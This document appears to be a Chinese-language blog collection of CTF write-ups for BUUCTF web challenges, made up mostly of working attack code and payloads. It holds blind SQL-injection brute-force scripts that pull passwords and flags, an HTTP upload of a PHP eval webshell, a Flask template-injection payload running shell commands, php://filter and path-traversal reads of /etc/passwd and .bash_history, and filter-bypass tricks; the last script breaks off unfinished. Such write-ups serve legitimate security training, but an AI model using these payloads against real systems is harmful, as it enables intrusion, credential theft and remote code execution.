```sql
1' union select group_concat(column_name) from information_schema.columns where table_name='flag'#
```

```
flag
```

```sql
1' union select flag from flag#
```

## [CISCN2019 总决赛 Day2 Web1]Easyweb

看源码感觉是sql注入，robots.txt下载源码

```
image.php.bak
```

```php
<﻿?php
include "config.php";

$id=isset($_GET["id"])?$_GET["id"]:"1";
$path=isset($_GET["path"])?$_GET["path"]:"";

$id=addslashes($id);
$path=addslashes($path);

$id=str_replace(array("\\0","%00","\\'","'"),"",$id);
$path=str_replace(array("\\0","%00","\\'","'"),"",$path);

$result=mysqli_query($con,"select * from images where id='{$id}' or path='{$path}'");
$row=mysqli_fetch_array($result,MYSQLI_ASSOC);

$path="./" . $row["path"];
header("Content-Type: image/jpeg");
readfile($path);
```

```
?id=\0&path=or sleep(3)#
```

```python
# -*- coding:utf-8 -*-
# Author: 0raN9e
# Challenge: [CISCN2019 总决赛 Day2 Web1]Easyweb
import requests

url=f'http://92ccbb87-37f4-41ee-997a-ea7b050c8832.node5.buuoj.cn:81/image.php?id=\\0&path='

flag = ''
for i in range(1, 50):
    head, tail = 32, 127
    while head < tail:
        mid = (head + tail) // 2
        #payload = f'or (ascii(substr((select(group_concat(table_name))from(information_schema.tables)where(table_schema=database())),{i},1))>{mid})--+'
        #images,users
        payload = f"or (ascii(substr((select(group_concat(column_name))from(information_schema.columns)where(table_name=0x7573657273)),{i},1))>{mid})--+"
        # 由于过滤了引号，可以使用十六进制转化
        #username,password
        payload = f"or (ascii(substr((select(group_concat(username,0x7e,password))from(users)),{i},1))>{mid})--+"
        #admin~af0a41e139a4c2257392
        r = requests.get(url + payload)
        if 'JFIF' in r.text:
            head = mid + 1
        else:
            tail = mid

        mid = (head + tail) // 2

    flag += chr(mid)
    print(flag)

    if head == 32:
        break
```

知道密码后登录，然后传马

```bash
POST /upload.php HTTP/1.1
Host: 92ccbb87-37f4-41ee-997a-ea7b050c8832.node5.buuoj.cn:81
Content-Length: 328
Cache-Control: max-age=0
Origin: http://92ccbb87-37f4-41ee-997a-ea7b050c8832.node5.buuoj.cn:81
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryURK54xKsm3nKRxB5
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/133.0.0.0 Safari/537.36 Edg/133.0.0.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Referer: http://92ccbb87-37f4-41ee-997a-ea7b050c8832.node5.buuoj.cn:81/user.php
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9,en;q=0.8,en-GB;q=0.7,en-US;q=0.6
Cookie: username=QE5FDx4%3D
Connection: close

------WebKitFormBoundaryURK54xKsm3nKRxB5
Content-Disposition: form-data; name="file"; filename="<?= @eval($_POST['cmd']);?>"
Content-Type: image/png

<?php @eval($_POST['cmd']);?>
------WebKitFormBoundaryURK54xKsm3nKRxB5
Content-Disposition: form-data; name="submit"

Submit
------WebKitFormBoundaryURK54xKsm3nKRxB5--
```

最后蚁剑连接

## [GYCTF2020]Ezsqli

用bp简单fuzz一下看看

```sql
1||1=1
```

```sql
2||1=2
```

```sql
2||length(database())>1
```

```sql
2||length(database())>100
```

检测完了，如果出NU1L说明为真，出现V&N为假

`sys.schema_table_statistics_with_buffer` 是 MySQL 中的一个系统视图，通常用于存储关于数据库中表的统计信息，特别是与查询优化相关的数据。这个视图包含了表的各种统计数据，如行数、索引大小、表的存储引擎等信息，通常由 MySQL 内部的查询优化器用来决定查询计划。

`sys.x$schema_flattened_keys` 是 MySQL 中的一个内部视图，主要用于显示数据库中表的键（key）信息，通常与表结构和索引相关。它属于 `sys` 库的一部分，`sys` 库是 MySQL 提供的一个用于收集系统级数据和诊断的特殊数据库。这个视图的作用是提供关于数据库中的键（如主键、外键、唯一索引等）的详细信息，通常用于数据库的性能调优和查询优化。

```python
# -*- coding:utf-8 -*-
# Author: 0raN9e
# Challenge: [GYCTF2020]Ezsqli
import requests

url = 'http://a3a2eb96-6ded-4948-bd48-e46b6320dae7.node5.buuoj.cn:81/index.php'
flag = ''

for i in range(1, 500):
    head, tail = 32, 127
    while head <= tail:
        mid = (head + tail) //2
        #payload=f"2||(ascii(substr(database(),{i},1))>{mid})"
        #payload=f"2||(ascii(substr((select group_concat(table_name) from sys.schema_table_statistics_with_buffer where table_schema=database()),{i},1))>{mid})"
        #payload=f"2||(ascii(substr((select group_concat(table_name) from sys.x$schema_flattened_keys where table_schema=database()),{i},1))>{mid})"
        # f1ag_1s_h3r3_hhhhh,users233333333333333
        payload=f"2||(ascii(substr((select group_concat(flag) from f1ag_1s_h3r3_hhhhh ),{i},1))>{mid})"

        data = {'id': payload}
        r = requests.post(url, data=data)
        if 'Nu1L' in r.text:
            head = mid + 1
        else:
            tail = mid - 1

        mid = (head + tail) // 2

    flag += chr(head)
    print(flag)

    if head == 32:
        break
```

## [RootersCTF2019]I_<3_Flask

```bash
http://c67b8621-8868-4bd5-9238-bef8af2358d1.node5.buuoj.cn:81/?name={{7*7}}
```

```python
http://c67b8621-8868-4bd5-9238-bef8af2358d1.node5.buuoj.cn:81/?name={{cycler.next['__g''lobals__'].__builtins__.__import__('os').popen('cat flag.txt').read()}}
```

## [NPUCTF2020]ezinclude

```html
<!--md5($secret.$name)===$pass -->
```

```bash
/?name=2
```

发现cookie值这边hash会变

根据提示md5(s e c r e t . secret.secret.name)===pass ，我们的hash值很有可能是md5(secret.$name)，如果参数pass传入cookies里面的hash值，可能就会成功。

```
?pass=576322dd496b99d07b5b0f7fa7934a25&name=1
```

```
/flflflflag.php
```

```bash
view-source:http://ae8c0a4f-c9dd-4db8-a848-a964c20de0c6.node5.buuoj.cn:81/flflflflag.php?file=php://filter/read=convert.base64-encode/resource=flflflflag.php
```

```php
<?php
$file=$_GET['file'];
if(preg_match('/data|input|zip/is',$file)){
	die('nonono');
}
@include($file);
echo 'include($_GET["file"])';
?>
```

扫一下

```bash
http://ae8c0a4f-c9dd-4db8-a848-a964c20de0c6.node5.buuoj.cn:81/flflflflag.php?file=php://filter/read=convert.base64-encode/resource=dir.php
```

```php
<?php
var_dump(scandir('/tmp'));
?>
```

```python
import requests
from io import BytesIO
payload = "<?php phpinfo()?>"
file_data = { 'file': BytesIO(payload.encode()) }
url = "http://ae8c0a4f-c9dd-4db8-a848-a964c20de0c6.node5.buuoj.cn:81/flflflflag.php?file=php://filter/string.strip_tags/resource=/etc/passwd"
r = requests.post(url=url, files=file_data, allow_redirects=False)
```

去dir.php看一下具体文件

```
ae8c0a4f-c9dd-4db8-a848-a964c20de0c6.node5.buuoj.cn:81/flflflflag.php?file=/tmp/phpiEiNTa
```

搜一下flag{

利用php7 segment fault特性（CVE-2018-14884)

## [NCTF2019]SQLi

```sql
sqlquery : select * from users where username='' and passwd=''
```

测了半天没测出来，看看wp

```bash
POST /index.php HTTP/1.1
Host: 2c767a3f-d8ee-4bfd-8111-79eadee4bde4.node5.buuoj.cn:81
Cache-Control: max-age=0
Accept-Encoding: gzip, deflate
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/133.0.0.0 Safari/537.36 Edg/133.0.0.0
Referer: http://2c767a3f-d8ee-4bfd-8111-79eadee4bde4.node5.buuoj.cn:81/
Origin: http://2c767a3f-d8ee-4bfd-8111-79eadee4bde4.node5.buuoj.cn:81
Content-Type: application/x-www-form-urlencoded
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Accept-Language: zh-CN,zh;q=0.9,en;q=0.8,en-GB;q=0.7,en-US;q=0.6
Content-Length: 74

username=\&passwd=||/**/1;%00
```

%00这是一个 **NULL 字符**，用于终止字符串。在一些数据库系统中，`%00` 会终止字符串处理，通常用来避开某些字符串长度检查。

可以发现跳转到welcome.php了

看一下robots.txt，里面指向hint.txt

```php
$black_list = "/limit|by|substr|mid|,|admin|benchmark|like|or|char|union|substring|select|greatest|%00|\'|=| |in|<|>|-|\.|\(\)|#|and|if|database|users|where|table|concat|insert|join|having|sleep/i";

If $_POST['passwd'] === admin's password,

Then you will get the flag;
```

```python
# -*- coding:utf-8 -*-
# Author: 0raN9e
import requests
from urllib import parse
import string
url = 'http://2c767a3f-d8ee-4bfd-8111-79eadee4bde4.node5.buuoj.cn:81/'

num = 0
result = ''
string= string.ascii_lowercase + string.digits + '_'
for i in range (1,60):
    if num == 1 :
        break
    for j in string:
        data = {
            "username":"\\",
            "passwd":"||/**/passwd/**/regexp/**/\"^{}\";{}".format((result+j),parse.unquote('%00'))
        }
        print(result+j)
        res = requests.post(url=url,data=data)
        if 'welcome' in res.text:
            result += j
            break
        if j=='_' and 'welcome' not in res.text:
            break
```

```
you_will_never_know7788990
```

主要考察的是使用regexp的使用，也好长时间没用了

## [网鼎杯 2018]Comment

开头有一个评论，感觉是xss，然后会跳转到登录界面，测不出来

```bash
githacker --url http://50b0e8c8-0669-4fc4-aeed-5430015dcb71.node5.buuoj.cn/.git/ --output-folder result
```

```php
<?php
include "mysql.php";
session_start();
if($_SESSION['login'] != 'yes'){
    header("Location: ./login.php");
    die();
}
if(isset($_GET['do'])){
switch ($_GET['do'])
{
case 'write':
    break;
case 'comment':
    break;
default:
    header("Location: ./index.php");
}
}
else{
    header("Location: ./index.php");
}
?>
```

```powershell
C:\Users\0raN9e\Desktop\tools\Web\GitHacker\result\07f8a4d8e6b1788fdff7d35b1a207e38>git log --all
commit e5b2a2443c2b6d395d06960123142bc91123148c (refs/stash)
Merge: bfbdf21 5556e3a
Author: root <[email protected]>
Date:   Sat Aug 11 22:51:17 2018 +0800

    WIP on master: bfbdf21 add write_do.php

commit 5556e3ad3f21a0cf5938e26985a04ce3aa73faaf
Author: root <[email protected]>
Date:   Sat Aug 11 22:51:17 2018 +0800

    index on master: bfbdf21 add write_do.php

commit bfbdf218902476c5c6164beedd8d2fcf593ea23b (HEAD -> master, origin/master, origin/HEAD)
Author: root <[email protected]>
Date:   Sat Aug 11 22:47:29 2018 +0800

    add write_do.php

C:\Users\0raN9e\Desktop\tools\Web\GitHacker\result\07f8a4d8e6b1788fdff7d35b1a207e38>git reset --hard  e5b2a2443c2b6d395d06960123142bc91123148c
HEAD is now at e5b2a24 WIP on master: bfbdf21 add write_do.php
```

```php
<?php
include "mysql.php";
session_start();
if($_SESSION['login'] != 'yes'){
    header("Location: ./login.php");
    die();
}
if(isset($_GET['do'])){
switch ($_GET['do'])
{
case 'write':
    $category = addslashes($_POST['category']);
    $title = addslashes($_POST['title']);
    $content = addslashes($_POST['content']);
    $sql = "insert into board
            set category = '$category',
                title = '$title',
                content = '$content'";
    $result = mysql_query($sql);
    header("Location: ./index.php");
    break;
case 'comment':
    $bo_id = addslashes($_POST['bo_id']);
    $sql = "select category from board where id='$bo_id'";
    $result = mysql_query($sql);
    $num = mysql_num_rows($result);
    if($num>0){
    $category = mysql_fetch_array($result)['category'];
    $content = addslashes($_POST['content']);
    $sql = "insert into comment
            set category = '$category',
                content = '$content',
                bo_id = '$bo_id'";
    $result = mysql_query($sql);
    }
    header("Location: ./comment.php?id=$bo_id");
    break;
default:
    header("Location: ./index.php");
}
}
else{
    header("Location: ./index.php");
}
?>
```

```bash
POST /login.php HTTP/1.1
Host: 50b0e8c8-0669-4fc4-aeed-5430015dcb71.node5.buuoj.cn:81
Cache-Control: max-age=0
Origin: http://50b0e8c8-0669-4fc4-aeed-5430015dcb71.node5.buuoj.cn:81
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/133.0.0.0 Safari/537.36 Edg/133.0.0.0
Cookie: PHPSESSID=jdbmpfofigst9rhjevno2blsg0
Content-Type: application/x-www-form-urlencoded
Accept-Encoding: gzip, deflate
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Referer: http://50b0e8c8-0669-4fc4-aeed-5430015dcb71.node5.buuoj.cn:81/login.php
Accept-Language: zh-CN,zh;q=0.9,en;q=0.8,en-GB;q=0.7,en-US;q=0.6
Content-Length: 35

username=zhangwei&password=zhangwei{{int(600-999)}}
```

测试666是答案

然后测了sql注入，去看了看wp，emmm有点ex这题

```php
 $sql = "insert into comment
            set category = '$category',
                content = '$content',
                bo_id = '$bo_id'";
```

```
title=2&category=a',content=(select database()),/*&content=111
```

结果会变成

```
 $sql = "insert into comment
            set category = 'a',content=(select database()),/*',
                content = '111',
                bo_id = '$bo_id'";
```

然后在conment.php里输入

```sql
content=*/#
```

这样就拼接起来了

写入shell看看

```sql
title=2&category=a',content=select "<?php eval($_POST[1]);?>" into outfile "/var/www/html/a.php/*&content=orange
```

没成功

`.bash_history` 是 Bash shell 中用于存储用户命令历史记录的文件。当你在终端中输入命令时，Bash 会将这些命令保存到内存中，并在会话结束时将它们写入 `.bash_history` 文件。

```
title=2&category=a',content=(select (load_file("/etc/passwd"))),/*&content=123
```

```bash
root:x:0:0:root:/root:/bin/bash daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin bin:x:2:2:bin:/bin:/usr/sbin/nologin sys:x:3:3:sys:/dev:/usr/sbin/nologin sync:x:4:65534:sync:/bin:/bin/sync games:x:5:60:games:/usr/games:/usr/sbin/nologin man:x:6:12:man:/var/cache/man:/usr/sbin/nologin lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin mail:x:8:8:mail:/var/mail:/usr/sbin/nologin news:x:9:9:news:/var/spool/news:/usr/sbin/nologin uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin proxy:x:13:13:proxy:/bin:/usr/sbin/nologin www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin backup:x:34:34:backup:/var/backups:/usr/sbin/nologin list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin irc:x:39:39:ircd:/var/run/ircd:/usr/sbin/nologin gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin libuuid:x:100:101::/var/lib/libuuid: syslog:x:101:104::/home/syslog:/bin/false mysql:x:102:105:MySQL Server,,,:/var/lib/mysql:/bin/false www:x:500:500:www:/home/www:/bin/bash
```

```sql
title=2&category=a',content=(select (load_file("/home/www/.bash_history"))),/*&content=123
```

```bash
cd /tmp/ unzip html.zip rm -f html.zip cp -r html /var/www/ cd /var/www/html/ rm -f .DS_Store service apache2 start
```

```sql
title=2&category=a',content=(select (load_file("/tmp/html/.DS_Store"))),/*&content=123
```

```bash
Bud1 strapIl bootstrapIlocblobF(
```

由于文件太大，不能完全显示

```
title=2&category=a',content=(select HEX(load_file("/tmp/html/.DS_Store"))),/*&content=123
```

```
00000001427564310000100000000800000010000000040A000000000000000000000000000000000000000000000800000008000000000000000000000000000000000000000002000000000000000B000000010000100000730074007200610070496C00000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000B000000090062006F006F007400730074007200610070496C6F63626C6F62000000100000004600000028FFFFFFFFFFFF00000000000B0063006F006D006D0065006E0074002E007000680070496C6F63626C6F6200000010000000CC0000002800000001FFFF000000000003006300730073496C6F63626C6F62000000100000015200000028FFFFFFFFFFFF0000000000190066006C00610067005F0038003900340036006500310066006600310065006500330065003400300066002E007000680070496C6F63626C6F6200000010000001D800000028FFFFFFFFFFFF0000000000050066006F006E00740073496C6F63626C6F62000000100000004600000098FFFFFFFFFFFF0000000000090069006E006400650078002E007000680070496C6F63626C6F6200000010000000CC0000009800000002FFFF000000000002006A0073496C6F63626C6F62000000100000015200000098FFFFFFFFFFFF000000000009006C006F00670069006E002E007000680070496C6F63626C6F6200000010000001D800000098FFFFFFFFFFFF000000000009006D007900730071006C002E007000680070496C6F63626C6F62000000100000004600000108FFFFFFFFFFFF00000000000600760065006E0064006F0072496C6F63626C6F6200000010000000CC00000108FFFFFFFFFFFF00000000000C00770072006900740065005F0064006F002E007000680070496C6F63626C6F62000000100000015200000108FFFFFFFFFFFF0000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000001000000000000080B000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000010000002000000001000000400000000100000080000000010000010000000001000002000000000100000400000000000000000100001000000000010000200000000001000040000000000100008000000000010001000000000001000200000000000100040000000000010008000000000001001000000000000100200000000000010040000000000001008000000000000101000000000000010200000000000001040000000000000108000000000000011000000000000001200000000000000140000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000003000000000000100B000000450000040A000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000104445344420000000100000000000000000000000000000000000000000000000200000020000000600000000000000001000000800000000100000100000000010000020000000000000000020000080000001800000000000000000100002000000000010000400000000001000080000000000100010000000000010002000000000001000400000000000100080000000000010010000000000001002000000000000100400000000000010080000000000001010000000000000102000000000000010400000000000001080000000000000110000000000000012000000000000001400000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000
```

```txt
f␀l␀a␀g␀_␀8␀9␀4␀6␀e␀1␀f␀f␀1␀e␀e␀3␀e␀4␀0␀f␀.␀p␀h␀p
```

```sql
title=2&category=a',content=(select HEX(load_file("/var/www/html/flag_8946e1ff1ee3e40f.php"))),/*&content=123
```

```
3C3F7068700A0924666C61673D22666C61677B37323965663932662D326265332D346531632D623631382D6634303434303031323661627D223B0A3F3E0A
#flag{729ef92f-2be3-4e1c-b618-f404400126ab}
```

每次都需要在comment.php里面输入`*/#`进行拼接，最后得到flag,这题质量还是挺高的

## [网鼎杯 2020 半决赛]AliceWebsite

有源码，先下载看看，能读取东西

```bash
http://85405268-ec05-4ab9-98c6-e9f007339cb8.node5.buuoj.cn:81/index.php?action=../../../etc/passwd
```

```
http://85405268-ec05-4ab9-98c6-e9f007339cb8.node5.buuoj.cn:81/index.php?action=../../../flag
```

## [HarekazeCTF2019]encode_and_encode

```php
<?php
error_reporting(0);

if (isset($_GET['source'])) {
  show_source(__FILE__);
  exit();
}

function is_valid($str) {
  $banword = [
    // no path traversal
    '\.\.',
    // no stream wrapper
    '(php|file|glob|data|tp|zip|zlib|phar):',
    // no data exfiltration
    'flag'
  ];
  $regexp = '/' . implode('|', $banword) . '/i';
  if (preg_match($regexp, $str)) {
    return false;
  }
  return true;
}

$body = file_get_contents('php://input');
$json = json_decode($body, true);

if (is_valid($body) && isset($json) && isset($json['page'])) {
  $page = $json['page'];
  $content = file_get_contents($page);
  if (!$content || !is_valid($content)) {
    $content = "<p>not found</p>\n";
  }
} else {
  $content = '<p>invalid request</p>';
}

// no data exfiltration!!!
$content = preg_replace('/HarekazeCTF\{.+\}/i', 'HarekazeCTF{&lt;censored&gt;}', $content);
echo json_encode(['content' => $content]);
```

大题思路是读取吧

用unicode进行绕过

```json
{"page":"\u0070\u0068\u0070\u003A\u002F\u002F\u0066\u0069\u006C\u0074\u0065\u0072\u002F\u0063\u006F\u006E\u0076\u0065\u0072\u0074\u002E\u0062\u0061\u0073\u0065\u0036\u0034\u002D\u0065\u006E\u0063\u006F\u0064\u0065\u002F\u0072\u0065\u0073\u006F\u0075\u0072\u0063\u0065\u003D\u002F\u0066\u006C\u0061\u0067"}
```

## [网鼎杯2018]Unfinish

典型的二次注入在register.php和login.php里反复横跳

好恶心

参考链接[[网鼎杯2018]Unfinish解题，五分钟带你解题-CSDN博客](https://blog.csdn.net/m0_69151365/article/details/140912171)，有点累按照这个思路来

先讲思路

先去注册，输入email,username,password,然后登录界面需要的是email和password,最后显示的是username,注入点是username

```sql
insert into tables values('$email','$username','$password')
```

所以需要注入中间这个点

通过数字拼接避免了 SQL 注入时常见的闭合引号问题。直接插入引号可能会破坏查询结构，但通过使用 `+` 运算符，攻击者可以操控查询，而不需要直接插入引号。

```sql
0' +(select ascii(database())) +'0
```

测试一下

```sql
0'+(select ascii(substr (database(),2,1)))+'0
```

发现一下waf,过滤了逗号，information等

```sql
substr(database() from 2 for 1)：这个部分会从数据库名称的第二个字符开始
```

```python
# -*- coding:utf-8 -*-
# Author: 0raN9e
import requests
import time
from bs4 import BeautifulSoup

url='http://fe499958-7c4c-48f3-a18a-78ec7d81f8c3.node5.buuoj.cn:81/'

register_url=url+"register.php"
login_url=url+"login.php"
flag = ''
for i in range(1, 50):
    #payload=f"0'+(select ascii(substr(database()from {i} for 1)))+'0 "# web
    payload=f"0'+(ascii(substr((select * from flag) from {i} for 1)))+'0"# 猜???

    data_register={
            #"email": f"{i}@gmail.com",
            "email": f"{i}@163.com",
            "username": payload,
            "password": "1"
        }
    register=requests.post(url=register_url,data=data_register)

    data_login={
            #"email": f"{i}@gmail.com",
            "email": f"{i}@163.com",
            "password": "1"
        }
    login=requests.post(url=login_url,data=data_login)
    html = login.text
    soup = BeautifulSoup(html, 'html.parser')
    text1 = soup.find('span', class_='user-name')
    ans = text1.text
    f = int(ans)
    if f == 0:
        break
    flag += chr(int(ans))
    print(flag)
```

网上都没讲好怎么爆表，都是直接猜的，我也顺从吧

## [CISCN2019 华东南赛区]Double Secret

```bash
http://7dbd6100-4acb-4408-8e1a-719e7725218f.node5.buuoj.cn:81/robots.txt
It is Android ctf
```

换了ua头没有显示

```
http://7dbd6100-4acb-4408-8e1a-719e7725218f.node5.buuoj.cn:81/secret
Tell me your secret.I will encrypt it so others can't see
```

```python
import requests

url = "http://7dbd6100-4acb-4408-8e1a-719e7725218f.node5.buuoj.cn:81/secret?secret="
ans = ''

for i in range(1, 500):
    res = requests.get(url + str(i))
    ans += res.text.strip()
    print(ans)
```

没有头绪直接放大

```bash
http://7dbd6100-4acb-4408-8e1a-719e7725218f.node5.buuoj.cn:81/secret?secret=333333333333
```

```python
File "/app/app.py", line 35, in secret
    if(secret==None):
        return 'Tell me your secret.I will encrypt it so others can\'t see'
    rc=rc4_Modified.RC4("HereIsTreasure")   #解密
    deS=rc.do_crypt(secret)

    a=render_template_string(safe(deS))

    if 'ciscn' in a.lower():
        return 'flag detected!'
Open an interactive python shell in this frame    return a
```

注意python的版本是2.7,大体应该是通过这个rc4加密一下然后模板注入,前阵子看了zacarx师傅的fenjing配合食用的自己也写一个看看

```python
from urllib.parse import quote
import requests
from flask import Flask, request

def rc4_main(key="init_key", message="init_message"):
    s_box = rc4_init_sbox(key)
    crypt = rc4_excrypt(message, s_box)
    url_encoded = quote(crypt, safe='')
    print("URL 编码结果：", url_encoded)
    return url_encoded

def rc4_init_sbox(key):
    s_box = list(range(256))
    j = 0
    key_length = len(key)
    for i in range(256):
        j = (j + s_box[i] + ord(key[i % key_length])) % 256
        s_box[i], s_box[j] = s_box[j], s_box[i]
    return s_box

def rc4_excrypt(plain, box):
    res = bytearray()
    i = j = 0
    for s in plain:
        i = (i + 1) % 256
        j = (j + box[i]) % 256
        box[i], box[j] = box[j], box[i]
        t = (box[i] + box[j]) % 256
        k = box[t]
        res.append(ord(s) ^ k)
    return res.decode('latin1')

app = Flask(__name__)
url = 'http://7dbd6100-4acb-4408-8e1a-719e7725218f.node5.buuoj.cn:81/secret?secret='

@app.route('/', methods=['GET'])
def index():
    payload = request.args.get('name', '')
    print("接收到的payload：", payload)
    ans = rc4_main("HereIsTreasure", payload)
    res = requests.get(url+ans)
